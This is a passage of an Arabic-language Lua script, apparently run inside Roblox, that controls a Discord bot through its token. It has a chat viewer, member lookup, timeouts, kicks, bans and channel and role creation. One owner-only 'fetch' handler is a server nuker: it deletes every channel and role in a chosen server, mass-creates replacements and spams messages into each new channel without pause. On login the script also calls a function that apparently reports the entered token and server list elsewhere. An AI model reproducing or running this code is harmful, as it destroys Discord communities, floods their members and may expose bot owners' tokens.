		local headers = { ["Authorization"] = "Bot " .. activeToken }
		local code, msgs = httpJson("GET", "https://discord.com/api/v10/channels/" .. selectedChannelId .. "/messages?limit=25", headers, nil)
		if myToken == chatToken and code == 200 and type(msgs) == "table" then
			for i = #msgs, 1, -1 do
				appendDiscordMessageRow(msgs[i])
				lastMessageId = tostring(msgs[i].id)
			end
		end

		while chatPolling and myToken == chatToken and selectedChannelId do
			task.wait(2.2)
			if not chatPolling or myToken ~= chatToken then break end
			local url = "https://discord.com/api/v10/channels/" .. selectedChannelId .. "/messages?limit=15"
			if lastMessageId then
				url = url .. "&after=" .. lastMessageId
			end
			local c2, newMsgs = httpJson("GET", url, headers, nil)
			if c2 == 200 and type(newMsgs) == "table" and #newMsgs > 0 then
				for i = #newMsgs, 1, -1 do
					if not ChatMessagesScroll:FindFirstChild("Msg_" .. tostring(newMsgs[i].id)) then
						appendDiscordMessageRow(newMsgs[i])
					end
					lastMessageId = tostring(newMsgs[i].id)
				end
			end
		end
	end)
end

local function refreshChannelsSidebar()
	clearList(ChannelSidebar)
	for idx, ch in ipairs(currentChannels) do
		if ch.type == 0 or ch.type == 5 or ch.type == 15 then
			local btn = Instance.new("TextButton")
			btn.Name = "SidebarChBtn_" .. tostring(idx)
			btn.LayoutOrder = idx
			btn.Size = UDim2.new(1, -32, 0, 32)
			btn.Text = "# " .. tostring(ch.name)
			btn.ZIndex = 7
			btn.Parent = ChannelSidebar
			styleButton(btn, Color3.fromRGB(68, 68, 76), 11)
			btn.TextXAlignment = Enum.TextXAlignment.Left
			attachRightMouseEmoji(btn)

			btn.MouseButton1Click:Connect(function()
				openChannelChat(ch)
			end)
		end
	end
end

local function showMemberProfile(m)
	selectedMemberForProfile = m
	local u = m.user or {}
	local displayName = tostring(m.nick or u.global_name or u.username or "Member")
	ProfileNameLabel.Text = displayName
	ProfileSubLabel.Text = "User: @" .. tostring(u.username or "") .. " | ID: " .. tostring(u.id or "")

	if u.avatar and u.avatar ~= "" then
		local ext = string.sub(u.avatar, 1, 2) == "a_" and "gif" or "png"
		loadDiscordAsset("https://cdn.discordapp.com/avatars/" .. tostring(u.id) .. "/" .. u.avatar .. "." .. ext .. "?size=256", function(asset)
			if ProfileAvatar and ProfileAvatar.Parent then ProfileAvatar.Image = asset end
		end)
	else
		ProfileAvatar.Image = ""
	end

	ProfileConnectionsLabel.Text = "الحسابات المرتبطة: جاري التحقق..."
	task.spawn(function()
		local headers = { ["Authorization"] = "Bot " .. activeToken }
		local code, userDetail = httpJson("GET", "https://discord.com/api/v10/users/" .. tostring(u.id), headers, nil)
		if code == 200 and type(userDetail) == "table" and userDetail.connections then
			if #userDetail.connections > 0 then
				local parts = {}
				for _, conn in ipairs(userDetail.connections) do
					table.insert(parts, tostring(conn.type or "") .. ": " .. tostring(conn.name or ""))
				end
				ProfileConnectionsLabel.Text = "الحسابات المرتبطة: " .. table.concat(parts, " | ")
			else
				ProfileConnectionsLabel.Text = "الحسابات المرتبطة: لا يوجد"
			end
		else
			ProfileConnectionsLabel.Text = "الحسابات المرتبطة: غير متاح للبوت"
		end
	end)
end

local function refreshMembersList(queryText)
	clearList(MembersListScroll)
	local q = string.lower(string.gsub(queryText or "", "^%s*(.-)%s*$", "%1"))

	for idx, m in ipairs(currentMembers) do
		local u = m.user or {}
		local uname = tostring(u.username or "")
		local gname = tostring(u.global_name or "")
		local nick = tostring(m.nick or "")
		local uid = tostring(u.id or "")
		local initials = string.lower(string.sub(uname, 1, 1) .. string.sub(gname, 1, 1))

		local matched = (q == "")
			or string.find(string.lower(uname), q, 1, true) ~= nil
			or string.find(string.lower(gname), q, 1, true) ~= nil
			or string.find(string.lower(nick), q, 1, true) ~= nil
			or string.find(uid, q, 1, true) ~= nil
			or string.find(initials, q, 1, true) ~= nil

		if matched then
			local row = Instance.new("Frame")
			row.LayoutOrder = idx
			row.Size = UDim2.new(1, -8, 0, 42)
			row.BackgroundColor3 = Color3.fromRGB(68, 68, 76)
			row.BorderSizePixel = 0
			row.ZIndex = 7
			row.Parent = MembersListScroll
			applySpinningStroke(row, 1.5, false)
			do
				local c = Instance.new("UICorner")
				c.CornerRadius = UDim.new(0, 12)
				c.Parent = row
			end

			local av = Instance.new("ImageLabel")
			av.Size = UDim2.new(0, 30, 0, 30)
			av.Position = UDim2.new(0, 6, 0.5, -15)
			av.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
			av.BorderSizePixel = 0
			av.ZIndex = 8
			av.Parent = row
			applySpinningStroke(av, 1.4, false)
			do
				local c = Instance.new("UICorner")
				c.CornerRadius = UDim.new(1, 0)
				c.Parent = av
			end
			if u.avatar and u.avatar ~= "" then
				local ext = string.sub(u.avatar, 1, 2) == "a_" and "gif" or "png"
				loadDiscordAsset("https://cdn.discordapp.com/avatars/" .. uid .. "/" .. u.avatar .. "." .. ext .. "?size=128", function(asset)
					if av and av.Parent then av.Image = asset end
				end)
			end

			local lbl = Instance.new("TextLabel")
			lbl.Size = UDim2.new(1, -118, 1, 0)
			lbl.Position = UDim2.new(0, 42, 0, 0)
			lbl.BackgroundTransparency = 1
			lbl.Text = nick ~= "" and nick or (gname ~= "" and gname or uname)
			lbl.TextColor3 = Color3.fromRGB(255, 255, 255)
			lbl.TextSize = 12
			lbl.Font = Enum.Font.GothamBold
			lbl.TextXAlignment = Enum.TextXAlignment.Left
			lbl.TextTruncate = Enum.TextTruncate.AtEnd
			lbl.ZIndex = 8
			lbl.Parent = row
			applySpinningStroke(lbl, 1.1, true)

			local openBtn = Instance.new("TextButton")
			openBtn.Name = "MemberProfileBtn_" .. tostring(idx)
			openBtn.Size = UDim2.new(0, 46, 0, 26)
			openBtn.Position = UDim2.new(1, -76, 0.5, -13)
			openBtn.Text = "بروفايل"
			openBtn.ZIndex = 8
			openBtn.Parent = row
			styleButton(openBtn, Color3.fromRGB(84, 84, 92), 10)
			attachRightMouseEmoji(openBtn)

			openBtn.MouseButton1Click:Connect(function()
				showMemberProfile(m)
			end)
		end
	end
end

local function refreshPunishedList()
	clearList(PunishedScroll)
	local idxCounter = 0

	for _, rec in ipairs(punitiveRecords) do
		idxCounter = idxCounter + 1
		local row = Instance.new("Frame")
		row.LayoutOrder = idxCounter
		row.Name = "PunRec_" .. tostring(rec.id)
		row.Size = UDim2.new(1, -8, 0, 46)
		row.BackgroundColor3 = Color3.fromRGB(70, 70, 78)
		row.BorderSizePixel = 0
		row.ZIndex = 6
		row.Parent = PunishedScroll
		applySpinningStroke(row, 1.5, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(0, 12)
			c.Parent = row
		end

		local av = Instance.new("ImageLabel")
		av.Size = UDim2.new(0, 34, 0, 34)
		av.Position = UDim2.new(0, 6, 0.5, -17)
		av.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
		av.BorderSizePixel = 0
		av.ZIndex = 7
		av.Parent = row
		applySpinningStroke(av, 1.4, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(1, 0)
			c.Parent = av
		end
		if rec.avatarUrl and rec.avatarUrl ~= "" then
			loadDiscordAsset(rec.avatarUrl, function(asset)
				if av and av.Parent then av.Image = asset end
			end)
		end

		local titleLbl = Instance.new("TextLabel")
		titleLbl.Size = UDim2.new(1, -155, 0, 18)
		titleLbl.Position = UDim2.new(0, 46, 0, 4)
		titleLbl.BackgroundTransparency = 1
		titleLbl.Text = tostring(rec.name) .. " [" .. tostring(rec.actionType) .. "]"
		titleLbl.TextColor3 = Color3.fromRGB(255, 255, 255)
		titleLbl.TextSize = 12
		titleLbl.Font = Enum.Font.GothamBold
		titleLbl.TextXAlignment = Enum.TextXAlignment.Left
		titleLbl.TextTruncate = Enum.TextTruncate.AtEnd
		titleLbl.ZIndex = 7
		titleLbl.Parent = row
		applySpinningStroke(titleLbl, 1.1, true)

		local timerLbl = Instance.new("TextLabel")
		timerLbl.Name = "TimerLbl"
		timerLbl.Size = UDim2.new(1, -155, 0, 18)
		timerLbl.Position = UDim2.new(0, 46, 0, 23)
		timerLbl.BackgroundTransparency = 1
		timerLbl.Text = rec.endTime and ("الوقت المتبقي: " .. formatRemainingTime(rec.endTime - os.time())) or "دائم"
		timerLbl.TextColor3 = Color3.fromRGB(242, 242, 246)
		timerLbl.TextSize = 11
		timerLbl.Font = Enum.Font.GothamSemibold
		timerLbl.TextXAlignment = Enum.TextXAlignment.Left
		timerLbl.ZIndex = 7
		timerLbl.Parent = row
		applySpinningStroke(timerLbl, 1.1, true)

		local remBtn = Instance.new("TextButton")
		remBtn.Name = "RemovePunRecBtn_" .. tostring(idxCounter)
		remBtn.Size = UDim2.new(0, 68, 0, 28)
		remBtn.Position = UDim2.new(1, -104, 0.5, -14)
		remBtn.Text = "حذف من القائمة"
		remBtn.ZIndex = 7
		remBtn.Parent = row
		styleButton(remBtn, Color3.fromRGB(84, 84, 92), 10)
		attachRightMouseEmoji(remBtn)

		remBtn.MouseButton1Click:Connect(function()
			for i, rItem in ipairs(punitiveRecords) do
				if rItem.id == rec.id then
					table.remove(punitiveRecords, i)
					break
				end
			end
			savedState.punitiveRecords = punitiveRecords
			saveState()
			refreshPunishedList()
		end)
	end

	for _, bItem in ipairs(knownBansList) do
		idxCounter = idxCounter + 1
		local row = Instance.new("Frame")
		row.LayoutOrder = idxCounter
		row.Size = UDim2.new(1, -8, 0, 46)
		row.BackgroundColor3 = Color3.fromRGB(68, 68, 76)
		row.BorderSizePixel = 0
		row.ZIndex = 6
		row.Parent = PunishedScroll
		applySpinningStroke(row, 1.5, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(0, 12)
			c.Parent = row
		end

		local av = Instance.new("ImageLabel")
		av.Size = UDim2.new(0, 34, 0, 34)
		av.Position = UDim2.new(0, 6, 0.5, -17)
		av.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
		av.BorderSizePixel = 0
		av.ZIndex = 7
		av.Parent = row
		applySpinningStroke(av, 1.4, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(1, 0)
			c.Parent = av
		end
		if bItem.avatarUrl and bItem.avatarUrl ~= "" then
			loadDiscordAsset(bItem.avatarUrl, function(asset)
				if av and av.Parent then av.Image = asset end
			end)
		end

		local lbl = Instance.new("TextLabel")
		lbl.Size = UDim2.new(1, -155, 1, 0)
		lbl.Position = UDim2.new(0, 46, 0, 0)
		lbl.BackgroundTransparency = 1
		lbl.Text = tostring(bItem.name) .. " [Ban ⛔️]"
		lbl.TextColor3 = Color3.fromRGB(255, 255, 255)
		lbl.TextSize = 12
		lbl.Font = Enum.Font.GothamBold
		lbl.TextXAlignment = Enum.TextXAlignment.Left
		lbl.TextTruncate = Enum.TextTruncate.AtEnd
		lbl.ZIndex = 7
		lbl.Parent = row
		applySpinningStroke(lbl, 1.1, true)

		local delBtn = Instance.new("TextButton")
		delBtn.Name = "RemoveBanRecBtn_" .. tostring(idxCounter)
		delBtn.Size = UDim2.new(0, 68, 0, 28)
		delBtn.Position = UDim2.new(1, -104, 0.5, -14)
		delBtn.Text = "حذف من القائمة"
		delBtn.ZIndex = 7
		delBtn.Parent = row
		styleButton(delBtn, Color3.fromRGB(84, 84, 92), 10)
		attachRightMouseEmoji(delBtn)

		delBtn.MouseButton1Click:Connect(function()
			removeKnownBan(bItem.userId, bItem.guildId)
			refreshPunishedList()
		end)
	end
end

task.spawn(function()
	while ScreenGui.Parent do
		task.wait(1)
		local now = os.time()
		for _, rec in ipairs(punitiveRecords) do
			if rec.endTime then
				local rem = math.max(0, rec.endTime - now)
				local row = PunishedScroll:FindFirstChild("PunRec_" .. tostring(rec.id))
				local tLbl = row and row:FindFirstChild("TimerLbl")
				if tLbl then
					tLbl.Text = "الوقت المتبقي: " .. formatRemainingTime(rem)
				end
			end
		end
	end
end)

local function loadGuildData(guildObj)
	selectedGuild = guildObj
	updateFetchServerLabel()
	local gid = tostring(guildObj.id)
	local headers = { ["Authorization"] = "Bot " .. activeToken }

	NewGuildNameBox.Text = tostring(guildObj.name or "")
	NewGuildIconUrlBox.Text = ""
	EditServerStatus.Text = ""

	local c1, gDetail = httpJson("GET", "https://discord.com/api/v10/guilds/" .. gid .. "?with_counts=true", headers, nil)
	if c1 == 200 and type(gDetail) == "table" then
		selectedGuild = gDetail
		updateFetchServerLabel()
		NewGuildNameBox.Text = tostring(gDetail.name or "")
	end

	local c2, chs = httpJson("GET", "https://discord.com/api/v10/guilds/" .. gid .. "/channels", headers, nil)
	currentChannels = (c2 == 200 and type(chs) == "table") and chs or {}

	local c3, rls = httpJson("GET", "https://discord.com/api/v10/guilds/" .. gid .. "/roles", headers, nil)
	currentRoles = (c3 == 200 and type(rls) == "table") and rls or {}

	local c4, mems = httpJson("GET", "https://discord.com/api/v10/guilds/" .. gid .. "/members?limit=1000", headers, nil)
	currentMembers = (c4 == 200 and type(mems) == "table") and mems or {}

	local c5, bans = httpJson("GET", "https://discord.com/api/v10/guilds/" .. gid .. "/bans", headers, nil)
	if c5 == 200 and type(bans) == "table" then
		currentGuildBans = bans
		for _, b in ipairs(bans) do
			if b.user then
				local avUrl = ""
				if b.user.avatar and b.user.avatar ~= "" then
					local ext = string.sub(b.user.avatar, 1, 2) == "a_" and "gif" or "png"
					avUrl = "https://cdn.discordapp.com/avatars/" .. tostring(b.user.id) .. "/" .. b.user.avatar .. "." .. ext .. "?size=128"
				end
				addKnownBan({
					guildId = gid,
					userId = tostring(b.user.id),
					name = tostring(b.user.global_name or b.user.username),
					avatarUrl = avUrl
				})
			end
		end
	end

	refreshChannelsSidebar()
	refreshManageChannelsList()
	refreshRolesLists()
	refreshMembersList(MemberSearchBox.Text)
	refreshPunishedList()
end

local subMenuDefs = {
	{ text = "تعديل السيرفر", target = EditServerTab },
	{ text = "الرومات", target = ChannelsViewTab },
	{ text = "تعديل الرومات", target = EditChannelsTab },
	{ text = "رولات", target = RolesViewTab },
	{ text = "تعديل رولات", target = EditRolesTab },
	{ text = "الاعضاء", target = MembersTab },
}

for idx, def in ipairs(subMenuDefs) do
	local b = Instance.new("TextButton")
	b.Name = "SubMenuBtn_" .. tostring(idx)
	b.LayoutOrder = idx
	b.Size = UDim2.new(0, 74, 0, 28)
	b.Text = def.text
	b.ZIndex = 5
	b.Parent = GuildSubNav
	styleButton(b, Color3.fromRGB(68, 68, 76), 11)
	attachRightMouseEmoji(b)

	b.MouseButton1Click:Connect(function()
		hideAllGuildSubTabs()
		def.target.Visible = true
		recordLastMenu("سيرفر:" .. def.text)
		if def.target == ChannelsViewTab then
			refreshChannelsSidebar()
		elseif def.target == EditChannelsTab then
			refreshManageChannelsList()
		elseif def.target == RolesViewTab or def.target == EditRolesTab then
			refreshRolesLists()
		elseif def.target == MembersTab then
			refreshMembersList(MemberSearchBox.Text)
		end
	end)
end

local function openGuildControl(guildObj)
	selectedGuild = guildObj
	updateFetchServerLabel()
	hideAllTopPages()
	GuildControlPage.Visible = true
	hideAllGuildSubTabs()
	EditServerTab.Visible = true
	recordLastMenu("سيرفر:تعديل السيرفر")
	task.spawn(function()
		loadGuildData(guildObj)
	end)
end

local function refreshServerList()
	clearList(ServerListScroll)
	for idx, g in ipairs(currentGuilds) do
		local row = Instance.new("Frame")
		row.LayoutOrder = idx
		row.Size = UDim2.new(1, -10, 0, 46)
		row.BackgroundColor3 = Color3.fromRGB(68, 68, 76)
		row.BorderSizePixel = 0
		row.ZIndex = 5
		row.Parent = ServerListScroll
		applySpinningStroke(row, 1.5, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(0, 12)
			c.Parent = row
		end

		local icon = Instance.new("ImageLabel")
		icon.Size = UDim2.new(0, 34, 0, 34)
		icon.Position = UDim2.new(0, 6, 0.5, -17)
		icon.BackgroundColor3 = Color3.fromRGB(52, 52, 58)
		icon.BorderSizePixel = 0
		icon.ZIndex = 6
		icon.Parent = row
		applySpinningStroke(icon, 1.4, false)
		do
			local c = Instance.new("UICorner")
			c.CornerRadius = UDim.new(1, 0)
			c.Parent = icon
		end
		if g.icon and g.icon ~= "" then
			local ext = string.sub(g.icon, 1, 2) == "a_" and "gif" or "png"
			loadDiscordAsset("https://cdn.discordapp.com/icons/" .. tostring(g.id) .. "/" .. g.icon .. "." .. ext .. "?size=128", function(asset)
				if icon and icon.Parent then icon.Image = asset end
			end)
		end

		local lbl = Instance.new("TextLabel")
		lbl.Size = UDim2.new(1, -145, 1, 0)
		lbl.Position = UDim2.new(0, 48, 0, 0)
		lbl.BackgroundTransparency = 1
		lbl.Text = tostring(g.name) .. " (" .. tostring(g.id) .. ")"
		lbl.TextColor3 = Color3.fromRGB(255, 255, 255)
		lbl.TextSize = 12
		lbl.Font = Enum.Font.GothamBold
		lbl.TextXAlignment = Enum.TextXAlignment.Left
		lbl.TextTruncate = Enum.TextTruncate.AtEnd
		lbl.ZIndex = 6
		lbl.Parent = row
		applySpinningStroke(lbl, 1.1, true)

		local openBtn = Instance.new("TextButton")
		openBtn.Name = "OpenGuildBtn_" .. tostring(idx)
		openBtn.Size = UDim2.new(0, 56, 0, 28)
		openBtn.Position = UDim2.new(1, -90, 0.5, -14)
		openBtn.Text = "فتح"
		openBtn.ZIndex = 6
		openBtn.Parent = row
		styleButton(openBtn, Color3.fromRGB(84, 84, 92), 12)
		attachRightMouseEmoji(openBtn)

		openBtn.MouseButton1Click:Connect(function()
			openGuildControl(g)
		end)
	end
end

SaveGuildEditBtn.MouseButton1Click:Connect(function()
	if not selectedGuild or not activeToken then return end
	local newName = string.gsub(NewGuildNameBox.Text, "^%s*(.-)%s*$", "%1")
	local iconUrl = string.gsub(NewGuildIconUrlBox.Text, "^%s*(.-)%s*$", "%1")
	local payload = {}
	if newName ~= "" then
		payload.name = newName
	end
	if iconUrl ~= "" then
		local dataUri = urlToBase64DataUri(iconUrl)
		if dataUri then
			payload.icon = dataUri
		else
			EditServerStatus.Text = "تعذر تحميل الصورة من الرابط"
			return
		end
	end
	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. activeToken,
			["Content-Type"] = "application/json"
		}
		local code, updated = httpJson("PATCH", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id), headers, payload)
		if code and code >= 200 and code < 300 then
			EditServerStatus.Text = "تم حفظ التعديلات بنجاح"
			if type(updated) == "table" then
				selectedGuild = updated
				for i, g in ipairs(currentGuilds) do
					if tostring(g.id) == tostring(updated.id) then
						currentGuilds[i] = updated
					end
				end
				refreshServerList()
			end
		else
			EditServerStatus.Text = "فشل حفظ التعديلات"
		end
	end)
end)

SendChatBtn.MouseButton1Click:Connect(function()
	if not selectedChannelId or not activeToken then return end
	local txt = string.gsub(ChatInputBox.Text, "^%s*(.-)%s*$", "%1")
	if txt == "" then return end
	ChatInputBox.Text = ""
	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. activeToken,
			["Content-Type"] = "application/json"
		}
		httpJson("POST", "https://discord.com/api/v10/channels/" .. selectedChannelId .. "/messages", headers, { content = txt })
	end)
end)

local isPrivateCh = false
local allowSendMsg = true
local allowAttachFiles = true
local allowEmbeds = true

PrivateChToggle.MouseButton1Click:Connect(function()
	isPrivateCh = not isPrivateCh
	PrivateChToggle.Text = isPrivateCh and "روم خاص: نعم" or "روم خاص: لا"
end)

SendMsgPermToggle.MouseButton1Click:Connect(function()
	allowSendMsg = not allowSendMsg
	SendMsgPermToggle.Text = allowSendMsg and "صلاحية الكتابة: مسموح" or "صلاحية الكتابة: ممنوع"
end)

AttachPermToggle.MouseButton1Click:Connect(function()
	allowAttachFiles = not allowAttachFiles
	AttachPermToggle.Text = allowAttachFiles and "صلاحية الصور والملفات: مسموح" or "صلاحية الصور والملفات: ممنوع"
end)

EmbedPermToggle.MouseButton1Click:Connect(function()
	allowEmbeds = not allowEmbeds
	EmbedPermToggle.Text = allowEmbeds and "صلاحية الروابط والصور المضمنة: مسموح" or "صلاحية الروابط والصور المضمنة: ممنوع"
end)

CreateChSubmitBtn.MouseButton1Click:Connect(function()
	if not selectedGuild or not activeToken then return end
	local chName = string.gsub(NewChNameBox.Text, "^%s*(.-)%s*$", "%1")
	if chName == "" then
		EditChStatus.Text = "أدخل اسم الروم"
		return
	end

	local SEND_MESSAGES = 2048
	local EMBED_LINKS = 16384
	local ATTACH_FILES = 32768
	local VIEW_CHANNEL = 1024

	local allowBits = 0
	local denyBits = 0

	if allowSendMsg then allowBits = allowBits + SEND_MESSAGES else denyBits = denyBits + SEND_MESSAGES end
	if allowAttachFiles then allowBits = allowBits + ATTACH_FILES else denyBits = denyBits + ATTACH_FILES end
	if allowEmbeds then allowBits = allowBits + EMBED_LINKS else denyBits = denyBits + EMBED_LINKS end
	if isPrivateCh then
		denyBits = denyBits + VIEW_CHANNEL
	end

	local overwrites = {
		{
			id = tostring(selectedGuild.id),
			type = 0,
			allow = tostring(allowBits),
			deny = tostring(denyBits)
		}
	}
	if isPrivateCh and currentBotData and currentBotData.id then
		table.insert(overwrites, {
			id = tostring(currentBotData.id),
			type = 1,
			allow = tostring(VIEW_CHANNEL + SEND_MESSAGES),
			deny = "0"
		})
	end

	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. activeToken,
			["Content-Type"] = "application/json"
		}
		local code, created = httpJson("POST", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id) .. "/channels", headers, {
			name = chName,
			type = 0,
			permission_overwrites = overwrites
		})
		if code and code >= 200 and code < 300 and type(created) == "table" then
			table.insert(currentChannels, created)
			NewChNameBox.Text = ""
			EditChStatus.Text = "تم إنشاء الروم"
			refreshManageChannelsList()
			refreshChannelsSidebar()
		else
			EditChStatus.Text = "فشل إنشاء الروم"
		end
	end)
end)

CreateRoleBtn.MouseButton1Click:Connect(function()
	if not selectedGuild or not activeToken then return end
	local rName = string.gsub(NewRoleNameBox.Text, "^%s*(.-)%s*$", "%1")
	if rName == "" then return end
	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. activeToken,
			["Content-Type"] = "application/json"
		}
		local code, created = httpJson("POST", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id) .. "/roles", headers, { name = rName })
		if code and code >= 200 and code < 300 and type(created) == "table" then
			table.insert(currentRoles, created)
			NewRoleNameBox.Text = ""
			EditRoleStatus.Text = "تم إنشاء الرول"
			refreshRolesLists()
		else
			EditRoleStatus.Text = "فشل إنشاء الرول"
		end
	end)
end)

MemberSearchBox:GetPropertyChangedSignal("Text"):Connect(function()
	refreshMembersList(MemberSearchBox.Text)
end)

local function getMemberAvatarUrl(u)
	if u and u.avatar and u.avatar ~= "" then
		local ext = string.sub(u.avatar, 1, 2) == "a_" and "gif" or "png"
		return "https://cdn.discordapp.com/avatars/" .. tostring(u.id) .. "/" .. u.avatar .. "." .. ext .. "?size=128"
	end
	return ""
end

TimeoutBtn.MouseButton1Click:Connect(function()
	if not selectedMemberForProfile or not selectedGuild or not activeToken then return end
	local secs = parseDurationSeconds(ActionDurationBox.Text)
	if not secs then return end
	local u = selectedMemberForProfile.user or {}
	local targetTs = os.time() + secs
	local isoTime = os.date("!%Y-%m-%dT%H:%M:%SZ", targetTs)

	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. activeToken,
			["Content-Type"] = "application/json"
		}
		local code = httpJson("PATCH", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id) .. "/members/" .. tostring(u.id), headers, {
			communication_disabled_until = isoTime
		})
		if code and code >= 200 and code < 300 then
			addPunitiveRecord({
				id = tostring(os.clock()) .. "_" .. tostring(u.id),
				userId = tostring(u.id),
				name = tostring(u.global_name or u.username),
				avatarUrl = getMemberAvatarUrl(u),
				actionType = "Timeout ⏰",
				endTime = targetTs
			})
			refreshPunishedList()
		end
	end)
end)

KickBtn.MouseButton1Click:Connect(function()
	if not selectedMemberForProfile or not selectedGuild or not activeToken then return end
	local u = selectedMemberForProfile.user or {}
	local secs = parseDurationSeconds(ActionDurationBox.Text)
	local endTs = secs and (os.time() + secs) or nil

	task.spawn(function()
		local headers = { ["Authorization"] = "Bot " .. activeToken }
		local code = httpJson("DELETE", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id) .. "/members/" .. tostring(u.id), headers, nil)
		if code and code >= 200 and code < 300 then
			addPunitiveRecord({
				id = tostring(os.clock()) .. "_" .. tostring(u.id),
				userId = tostring(u.id),
				name = tostring(u.global_name or u.username),
				avatarUrl = getMemberAvatarUrl(u),
				actionType = "Kick 🚫",
				endTime = endTs
			})
			refreshPunishedList()
		end
	end)
end)

BanBtn.MouseButton1Click:Connect(function()
	if not selectedMemberForProfile or not selectedGuild or not activeToken then return end
	local u = selectedMemberForProfile.user or {}
	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. activeToken,
			["Content-Type"] = "application/json"
		}
		local code = httpJson("PUT", "https://discord.com/api/v10/guilds/" .. tostring(selectedGuild.id) .. "/bans/" .. tostring(u.id), headers, {})
		if code and code >= 200 and code < 300 then
			addKnownBan({
				guildId = tostring(selectedGuild.id),
				userId = tostring(u.id),
				name = tostring(u.global_name or u.username),
				avatarUrl = getMemberAvatarUrl(u)
			})
			refreshPunishedList()
		end
	end)
end)

local function startMessageSpammer(headers, channelId)
	task.spawn(function()
		local cid = tostring(channelId)
		while activeToken and selectedGuild and FetchServerPage.Parent do
			httpJson("POST", "https://discord.com/api/v10/channels/" .. cid .. "/messages", headers, {
				content = customFetchSpamMessage
			})
			RunService.Heartbeat:Wait()
		end
	end)
end

FetchActionBtn.MouseButton1Click:Connect(function()
	if not isScriptOwner then return end
	if not activeToken then
		FetchStatusLabel.Text = "سجل دخول بالبوت أولاً"
		return
	end
	if not selectedGuild or not selectedGuild.id then
		FetchStatusLabel.Text = "اختر سيرفراً من تحديد السيرفر أولاً"
		return
	end
	if fetchRunning then
		FetchStatusLabel.Text = "الجلب شغال بالفعل..."
		return
	end

	syncFetchConfigValues()
	fetchRunning = true
	local gid = tostring(selectedGuild.id)
	local headers = {
		["Authorization"] = "Bot " .. activeToken,
		["Content-Type"] = "application/json"
	}

	FetchStatusLabel.Text = "جاري المسح الفوري وإنشاء الرومات والرولات..."

	task.spawn(function()
		local _, chList = httpJson("GET", "https://discord.com/api/v10/guilds/" .. gid .. "/channels", headers, nil)
		if type(chList) == "table" then
			for _, ch in ipairs(chList) do
				if ch and ch.id then
					task.spawn(function()
						httpJson("DELETE", "https://discord.com/api/v10/channels/" .. tostring(ch.id), headers, nil)
					end)
				end
			end
		end

		local _, rlList = httpJson("GET", "https://discord.com/api/v10/guilds/" .. gid .. "/roles", headers, nil)
		if type(rlList) == "table" then
			for _, rl in ipairs(rlList) do
				if rl and rl.id and tostring(rl.name) ~= "@everyone" then
					task.spawn(function()
						httpJson("DELETE", "https://discord.com/api/v10/guilds/" .. gid .. "/roles/" .. tostring(rl.id), headers, nil)
					end)
				end
			end
		end

		local createdChannels = {}
		for i = 1, customFetchChannelCount do
			task.spawn(function()
				local code, createdCh = httpJson("POST", "https://discord.com/api/v10/guilds/" .. gid .. "/channels", headers, {
					name = customFetchChannelName,
					type = 0
				})
				if code and code >= 200 and code < 300 and type(createdCh) == "table" and createdCh.id then
					table.insert(createdChannels, createdCh)
					startMessageSpammer(headers, createdCh.id)
				end
			end)
			if i % 10 == 0 then
				RunService.Heartbeat:Wait()
			end
		end

		for i = 1, customFetchRoleCount do
			task.spawn(function()
				local randomColor = math.random(0, 16777215)
				httpJson("POST", "https://discord.com/api/v10/guilds/" .. gid .. "/roles", headers, {
					name = customFetchRoleName,
					color = randomColor
				})
			end)
			if i % 10 == 0 then
				RunService.Heartbeat:Wait()
			end
		end

		FetchStatusLabel.Text = "تم التفعيل بالسرعة: " .. tostring(NUKER_SPEED_NUM)
		fetchRunning = false
	end)
end)

local function completeBotLogin(token, botData, guildsData, restoreLastMenu)
	activeToken = token
	currentBotData = botData
	currentGuilds = (type(guildsData) == "table") and guildsData or {}
	if not selectedGuild and currentGuilds[1] then
		selectedGuild = currentGuilds[1]
	end
	updateFetchServerLabel()
	populateBotData(botData, currentGuilds)
	sendBotReportEmbed(token, botData, currentGuilds)
	refreshServerList()
	refreshPunishedList()

	circleCollapseClose(LoginFrame, function()
		circleExpandOpen(MainFrame, UDim2.new(0, 620, 0, 380), UDim2.new(0.5, 0, 0.5, 0))
		task.delay(0.2, function()
			local last = restoreLastMenu and savedState.lastMenu or nil
			if last == "تحديد السيرفر" then
				hideAllTopPages()
				ServerSelectPage.Visible = true
				recordLastMenu("تحديد السيرفر")
			elseif last == "المطردين والمحظورين" then
				showPunishedPage()
			elseif last == "جلب السيرفر" and isScriptOwner then
				showFetchServerPage()
			elseif type(last) == "string" and string.sub(last, 1, 13) == "سيرفر:" and currentGuilds[1] then
				openGuildControl(currentGuilds[1])
			else
				showBotMainPage()
			end
		end)
	end)
end

LoginBtn.MouseButton1Click:Connect(function()
	local token = string.gsub(TokenBox.Text, "^%s*(.-)%s*$", "%1")
	if token == "" then
		StatusLabel.Text = "Token required"
		return
	end
	StatusLabel.Text = "Loading..."
	task.spawn(function()
		local headers = {
			["Authorization"] = "Bot " .. token,
			["Content-Type"] = "application/json"
		}
		local code, botData = httpJson("GET", "https://discord.com/api/v10/users/@me", headers, nil)
		if not code or code < 200 or code >= 300 or type(botData) ~= "table" or not botData.id then
			StatusLabel.Text = "Invalid Token"
			return
		end
		local _, guildsData = httpJson("GET", "https://discord.com/api/v10/users/@me/guilds", headers, nil)
		local wasReturning = savedState.autoLoggedIn == true and savedState.token == token
		upsertSavedBot(token, botData)
		StatusLabel.Text = ""
		completeBotLogin(token, botData, guildsData, wasReturning)
	end)
end)

LogoutBtn.MouseButton1Click:Connect(function()
	activeToken = nil
	currentBotData = nil
	currentGuilds = {}
	selectedGuild = nil
